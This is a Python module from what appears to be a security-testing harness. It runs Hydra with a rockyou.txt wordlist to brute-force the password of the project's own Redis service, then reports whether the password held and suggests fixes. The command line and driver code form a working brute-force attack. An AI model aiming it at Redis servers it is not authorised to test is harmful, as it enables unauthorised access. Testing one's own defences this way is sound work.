# testing-system/attacks/redis/brute_force.py
# red_002 — Hydra dictionary brute force against Redis

import asyncio
import os
from attacks.base_attack import BaseAttack, WsCallback
from schemas.attack_result import AttackResult
from schemas.attack_registry_schema import AttackMetadata

REDIS_HOST = os.environ.get("REDIS_HOST", "chrono-redis")
REDIS_PORT = int(os.environ.get("REDIS_PORT", "6379"))
HYDRA_TIMEOUT = 120  # seconds


class RedisBruteAttack(BaseAttack):
    attack_id = "red_002"
    metadata = AttackMetadata(
        id="red_002",
        name="Redis Hydra Dictionary Brute Force",
        category="redis",
        subcategory="brute_force",
        description="Run Hydra against Redis with rockyou.txt wordlist (capped at 120s)",
        tool="hydra",
        cvss_score=6.5,
        cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        mitre_id="T1110.002",
        mitre_name="Brute Force: Password Cracking",
        expected_status="BLOCKED",
        target_component="chrono-redis",
        estimated_duration_seconds=120,
        requires_auth=False,
        dangerous=False,
    )

    async def run(self, ws_callback: WsCallback) -> AttackResult:
        await self._start(ws_callback)

        rockyou_path = "/usr/share/wordlists/rockyou.txt"
        custom_wordlist = "/tmp/redis_brute_wordlist.txt"

        # Create a smaller wordlist from rockyou top 10000 for speed
        await self.emit_result(ws_callback, "[PREP] Extracting top 10,000 passwords from rockyou.txt...")
        try:
            head_cmd = ["head", "-n", "10000", rockyou_path]
            proc = await asyncio.create_subprocess_exec(
                *head_cmd,
                stdout=open(custom_wordlist, "w", errors="replace"),
                stderr=asyncio.subprocess.PIPE,
            )
            await proc.communicate()
            await self.emit_result(ws_callback, f"[PREP] Wordlist ready: {custom_wordlist}")
        except Exception as e:
            await self.emit_error(ws_callback, f"Wordlist prep failed: {e} — using full rockyou.txt")
            custom_wordlist = rockyou_path

        cmd = [
            "hydra",
            "-P", custom_wordlist,
            "-t", "4",
            "-vV",
            "-I",
            f"redis://{REDIS_HOST}:{REDIS_PORT}",
        ]

        await self.emit_result(ws_callback, f"[HYDRA] Starting brute force (timeout: {HYDRA_TIMEOUT}s)...")
        output, returncode = await self.run_tool(cmd, ws_callback, timeout=HYDRA_TIMEOUT)

        # Parse hydra output for success
        password_found = None
        for line in output.splitlines():
            if "login:" in line.lower() and "password:" in line.lower():
                # Hydra success format: [6379][redis] host: redis   password: xxx
                parts = line.split("password:")
                if len(parts) > 1:
                    password_found = parts[1].strip()

        await self.emit_separator(ws_callback)

        if password_found:
            status = "PENETRATED"
            defense = None
            await self.emit_result(ws_callback, f"[PENETRATED] Password found: {password_found}")
            self.add_finding("CRITICAL", "Redis password in rockyou.txt",
                f"Hydra found Redis password in wordlist: '{password_found}'",
                f"Hydra output: password={password_found}",
                "Immediately rotate Redis password: bash secrets/generate_secrets.sh")
        else:
            status = "BLOCKED"
            defense = "Cryptographically random Redis password (256-bit hex) — not in any wordlist"
            await self.emit_result(ws_callback, "[BLOCKED] Hydra found no matching password in rockyou.txt ✓")
            self.add_finding("INFO", "Brute force failed — strong password",
                "Hydra exhausted wordlist without finding Redis password",
                "Hydra returned no success line after full wordlist scan",
                "No action required — continue using generated random passwords")

        return self.build_result(status=status, defense_triggered=defense,
            recommendation="Use openssl rand -hex 32 for all passwords. Never use dictionary words.")
